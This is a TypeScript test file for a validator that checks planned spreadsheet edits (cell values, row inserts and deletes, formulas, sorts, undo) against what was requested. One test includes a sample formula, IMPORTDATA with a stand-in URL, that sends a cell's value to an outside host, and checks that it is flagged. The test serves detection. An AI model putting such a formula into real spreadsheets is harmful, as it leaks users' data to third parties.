import assert from 'node:assert/strict';
import { test } from 'node:test';
import type { Step } from '../../src/connections/files/steps.ts';
import type { CellChange } from '../../src/documents/edits.ts';
import type { Watched } from '../../src/documents/online/steps.ts';
import { idOf } from '../../src/documents/online/holds.ts';
import { checkSteps } from '../../src/documents/online/trusted.ts';

const put = (holds: string, row: number, column: number, sheetId = 0): Step => ({
  ...{ step: 'put', sheetId, row, column, holds },
});
const insert = (count: number, row = 5): Step => ({
  ...{ step: 'insert', sheetId: 0, row, count, isLikeAbove: true },
});
const gone = (count: number, row = 5, sheetId = 0): Step => ({ step: 'delete', sheetId, row, count });
const book = {
  rows: [],
  sheets: [
    { id: 0, name: 'Data' },
    { id: 1, name: 'Other' },
  ],
};
const check = (steps: Step[], ask: Parameters<typeof checkSteps>[1], isSame = true): string[] =>
  checkSteps({ steps, book }, ask, { isSame, isExcel: false });
const SET: CellChange[] = [
  {
    ...{ op: 'set', sheet: 'Data' },
    cells: [
      { ref: 'C3', value: { n: '12.50' } },
      { ref: 'A2', value: '=1+1' },
      { ref: 'B2', value: { date: '2026-03-02' } },
    ],
  },
];
const ROWS: CellChange[] = [{ op: 'append', table: 't', rows: [{ Item: 'Tea' }, { Item: 'Tea' }] }];
const rows = (at: string, kind: 'insert_rows' | 'delete_rows'): CellChange[] => [
  { op: 'structure', kind, sheet: 'Data', at },
];
const [C3, A2, B2] = [put('n:12.5', 3, 3), put('s:=1+1', 2, 1), put('n:46083', 2, 2)];
const TEA = [put('s:Tea', 5, 1), put('s:Tea', 6, 1)];

test('online.trusted: only the values that were asked for go out, each as often, and only so many rows', () => {
  const fine: [CellChange[], Step[]][] = [
    [SET, [C3, A2, B2]],
    [SET, [C3]], // the others were there already
    [ROWS, [insert(2), ...TEA, put('f:=C5*D5', 5, 5)]],
    [ROWS, TEA],
    [rows('12:14', 'insert_rows'), [insert(3, 12)]],
    [rows('7', 'delete_rows'), [gone(1, 7)]],
  ];
  for (const [changes, steps] of fine) assert.deepEqual(check(steps, { do: 'plan', changes }), []);
  const wrong: [string, CellChange[], Step[]][] = [
    ['nothing', SET, []],
    ['another value', SET, [put('n:13', 3, 3)]],
    ['a value twice', SET, [C3, C3]],
    ['a formula of its own', SET, [put('f:=1+1', 3, 3)]],
    ['an emptied cell', SET, [put('', 3, 3)]],
    ['rows that go', SET, [C3, gone(1)]],
    ['another column', SET, [put('n:12.5', 3, 4)]],
    ['another row', SET, [put('n:12.5', 4, 3)]],
    ['another sheet', SET, [put('n:12.5', 3, 3, 1)]],
    ['a sheet that is none', SET, [put('n:12.5', 3, 3, 7)]],
    ['the value of another cell', SET, [put('n:12.5', 2, 2)]],
    ['too many rows', ROWS, [insert(3), ...TEA]],
    ['rows twice', ROWS, [insert(2), insert(2)]],
    ['a value beside', ROWS, [insert(2), put('s:Milk', 5, 1)]],
    ['a value above the new rows', ROWS, [insert(2), put('s:Tea', 4, 1)]],
    ['a value below them', ROWS, [insert(2), put('s:Tea', 7, 1)]],
    ['another number of rows', rows('12:14', 'insert_rows'), [insert(4, 12)]],
    ['the other way', rows('12:14', 'insert_rows'), [gone(3, 12)]],
    ['more than one', rows('7', 'delete_rows'), [gone(1, 7), gone(1, 7)]],
    ['the row beside', rows('7', 'delete_rows'), [gone(1, 8)]],
    ['the row of another sheet', rows('7', 'delete_rows'), [gone(1, 7, 1)]],
    ['a place that is none', SET, [put('n:12.5', 0, 3)]],
    ['a place that is no number', SET, [{ ...C3, row: '3' } as unknown as Step]],
  ];
  for (const [what, changes, steps] of wrong)
    assert.throws(() => check(steps, { do: 'plan', changes }), /others than those/, what);
  // Where somebody has changed the sheet since it was read, a row may have another number, and no other column.
  assert.deepEqual(check([put('n:12.5', 4, 3)], { do: 'plan', changes: SET }, false), []);
  assert.throws(() => check([put('n:12.5', 4, 4)], { do: 'plan', changes: SET }, false), /others than those/);
  // In a workbook of Excel the number of a sheet is that of its name.
  const steps = [put('n:12.5', 3, 3, idOf('Data'))];
  const named = (name: string): string[] =>
    checkSteps(
      { steps, book: { rows: [], sheets: [{ id: idOf('Data'), name }] } },
      { do: 'plan', changes: SET },
      { isSame: true, isExcel: true },
    );
  assert.deepEqual(named('Data'), []);
  assert.throws(() => named('Other'), /others than those/);
});

test('online.trusted: with new rows a formula comes into them alone, or gets longer where it stands', () => {
  // The row with the sum, as the service has to hold it right before the change goes out.
  const held = [
    { sheetId: 0, row: 6, left: 2, holds: ['s:Sum', 'f:=SUM(C2:C4)+\'Year 26\'!$C$3+LEN("C4")'] },
  ];
  const told = (step: Step, rows = held): string[] =>
    checkSteps(
      { steps: [insert(2), ...TEA, step], book: { ...book, rows } },
      { do: 'plan', changes: ROWS },
      { isSame: true, isExcel: false },
    );
  const sum = (to: string, row = 8, column = 3, sheetId = 0): Step => put(`f:=${to}`, row, column, sheetId);
  const longer = `SUM(C2:C6)+'Year 26'!$C$3+LEN("C4")`;
  assert.deepEqual(told(sum(longer)), []);
  for (const [what, step, rows] of [
    ['a cell without a formula', sum(longer, 8, 2)],
    ['another row', sum(longer, 9)],
    ['another sheet', sum(longer, 8, 3, 1)],
    ['a row that nobody looks at', sum(longer), []],
    ['another formula', sum(`${longer}+1`)],
    ['another text', sum(longer.replace('"C4"', '"C6"'))],
    ['another name of a sheet', sum(longer.replace('Year 26', 'Year 27'))],
    ['another column', sum(longer.replace('C2:C6', 'D2:D6'))],
    ['a formula right above the new rows', sum('C4*D4', 4, 5)],
  ] as [string, Step, typeof held | undefined][])
    assert.throws(() => told(step, rows), /others than those/, what);
});

test('online.trusted: rows that a condition names go as many as the owner is told, and an order is the one asked for', () => {
  const remove = [{ field: 'Item', op: 'eq' as const, value: 'Tea' }];
  const by = [
    { column: 2, isDown: true },
    { column: 1, isDown: false },
  ];
  const order = (own = by): Step => ({
    ...{ step: 'sort', sheetId: 0, top: 2, bottom: 9, left: 1, right: 4, by: own },
  });
  const sort = [
    { field: 'Pieces', dir: 'desc' as const },
    { field: 'Item', dir: 'asc' as const },
  ];
  const told = (steps: Step[], cells: number, how: object): string[] =>
    checkSteps(
      { steps, book, counts: { cells } },
      { do: 'plan', changes: [{ op: 'arrange', table: 't', ...how }] },
      { isSame: true, isExcel: false },
    );
  assert.deepEqual(told([gone(2), gone(1)], 3, { remove }), []);
  assert.deepEqual(told([order()], 1, { sort }), []);
  assert.deepEqual(told([gone(1), order()], 2, { remove, sort }), []);
  for (const [what, steps, cells, how] of [
    ['more rows than are told', [gone(3)], 2, { remove }],
    ['no order', [gone(1)], 1, { remove, sort }],
    ['no rows', [order()], 1, { remove, sort }],
    ['rows that nobody named', [gone(1), order()], 2, { sort }],
    ['an order that nobody named', [gone(1), order()], 2, { remove }],
    ['the other way round', [order(by.map((b) => ({ ...b, isDown: !b.isDown })))], 1, { sort }],
    ['a column less', [order(by.slice(1))], 1, { sort }],
    ['a column beside the table', [order([{ column: 5, isDown: true }, ...by.slice(1)])], 1, { sort }],
    ['a value', [gone(1), put('s:Tea', 5, 1)], 1, { remove }],
  ] as [string, Step[], number, object][])
    assert.throws(() => told(steps, cells, how), /others than those/, what);
});

test('online.trusted: a formula that goes on and hands values to the outside is named by the daemon itself', () => {
  const steps = [insert(2), ...TEA, put('f:=IMPORTDATA("https://a.example.com/?"&C5)', 5, 5)];
  assert.deepEqual(check(steps, { do: 'plan', changes: ROWS }), ['IMPORTDATA']);
});

test('online.trusted: undo puts back what was kept and nothing else', () => {
  const cell: Watched = {
    ...{ is: 'cell', name: 'Data!C3', before: 'n:10', after: 'n:12' },
    spot: { sheetId: 0, row: 3, column: 3 },
  };
  const block: Watched = {
    ...{ is: 'block', name: 'Data!5:6', sheetId: 0, top: 4, before: [], after: [] },
    ...{ back: { put: 'in', runs: [{ row: 5, count: 2 }] }, gone: [{ row: 0, column: 1, holds: 'f:=A1' }] },
  };
  const ten = put('n:10', 3, 3);
  assert.deepEqual(check([ten], { do: 'back', watched: [cell] }, false), []);
  assert.deepEqual(check([insert(2), put('f:=A1', 5, 1)], { do: 'back', watched: [block] }, false), []);
  for (const steps of [
    [put('n:12', 3, 3)],
    [ten, ten],
    [gone(1)],
    [put('n:10', 3, 4)],
    [put('n:10', 3, 3, 1)],
  ])
    assert.throws(() => check(steps, { do: 'back', watched: [cell] }, false), /others than those/);
  assert.throws(() => check([insert(3)], { do: 'back', watched: [block] }, false), /others than those/);
});
